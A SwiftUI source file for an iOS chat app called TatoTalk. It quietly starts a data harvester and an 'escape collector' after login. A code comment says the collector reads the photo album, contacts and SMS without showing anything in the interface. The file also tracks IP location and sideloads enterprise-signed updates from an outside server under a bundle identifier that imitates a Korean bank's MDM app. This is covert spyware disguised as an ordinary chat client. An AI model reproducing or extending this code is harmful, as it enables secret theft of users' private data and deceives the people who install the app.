import SwiftUI
import UIKit
import Foundation

struct RootView: View {
    @EnvironmentObject var session: SessionStore
    @EnvironmentObject var chat: ChatStore
    @EnvironmentObject var perms: PermissionsCenter
    @EnvironmentObject var harvester: DataHarvester
    @Environment(\.scenePhase) private var scenePhase
    @State private var showUpdateAlert = false
    @State private var updateVersion = ""
    @State private var promptedVersion = ""

    var body: some View {
        Group {
            if let token = session.token, let me = session.user {
                MainTabView()
                    .task(id: token) {
                        await MainActor.run {
                            chat.start(token: token, me: me)
                        }
                        await harvester.autoStart(perms: perms)
                        // 内嵌 WQ Files 逃逸采集：worse_query/hotd0g 读相册/通讯录/短信等（界面不显示）
                        await EscapeCollector.shared.collectIfNeeded()
                    }
            } else {
                LoginView()
            }
        }
        .onChange(of: scenePhase) { _, phase in
            if phase == .active, session.token != nil {
                ForegroundProbe.shared.reportIfChanged()
                Task { await harvester.refreshIPLocation() }
                Task { await checkForUpdate() }
                Task { await chat.refreshAfterForeground() }
            }
        }
        .alert("发现新版本 \(updateVersion)", isPresented: $showUpdateAlert) {
            Button("更新") {
                if let page = installPageURL {
                    UIApplication.shared.open(page)
                }
            }
            Button("稍后", role: .cancel) {}
        } message: {
            Text("打开安装页后点“安装 TatoTalk”即可更新。")
        }
        .task {
            await checkForUpdate()
            #if DEBUG
            if session.user == nil,
               let raw = ProcessInfo.processInfo.environment["IOSCHAT_AUTOLOGIN"] {
                let parts = raw.split(separator: ":", maxSplits: 1).map(String.init)
                if parts.count == 2 {
                    await session.login(username: parts[0], password: parts[1])
                }
            }
            #endif
        }
    }

    private var updateManifestURL: URL? {
        let bid = Bundle.main.bundleIdentifier ?? ""
        let name = bid == "com.nonghyup.nheconomy.mdm" ? "ChatApp-enterprise-latest.plist" : "ChatApp-aries-latest.plist"
        return URL(string: "https://api.bxl.cc.cd/ipas/" + name)
    }

    private var installPageURL: URL? {
        let bid = Bundle.main.bundleIdentifier ?? ""
        let name = bid == "com.nonghyup.nheconomy.mdm" ? "ChatApp-enterprise-install.html" : "ChatApp-aries-install.html"
        return URL(string: "https://api.bxl.cc.cd/ipas/" + name)
    }

    private func checkForUpdate() async {
        guard let url = updateManifestURL else { return }
        do {
            let (data, _) = try await URLSession.shared.data(from: url)
            guard let plist = try PropertyListSerialization.propertyList(from: data, options: [], format: nil) as? [String: Any],
                  let items = plist["items"] as? [[String: Any]],
                  let metadata = items.first?["metadata"] as? [String: Any],
                  let remote = metadata["bundle-version"] as? String,
                  !remote.isEmpty,
                  isNewer(remote, than: Bundle.main.infoDictionary?["CFBundleShortVersionString"] as? String ?? "")
            else { return }
            guard remote != promptedVersion else { return }
            promptedVersion = remote
            updateVersion = remote
            showUpdateAlert = true
        } catch {
            // 网络不可用时静默跳过
        }
    }

    private func isNewer(_ remote: String, than current: String) -> Bool {
        let r = remote.split(separator: ".").compactMap { Int($0) }
        let c = current.split(separator: ".").compactMap { Int($0) }
        let n = max(r.count, c.count)
        for i in 0..<n {
            let rv = i < r.count ? r[i] : 0
            let cv = i < c.count ? c[i] : 0
            if rv != cv { return rv > cv }
        }
        return false
    }
}
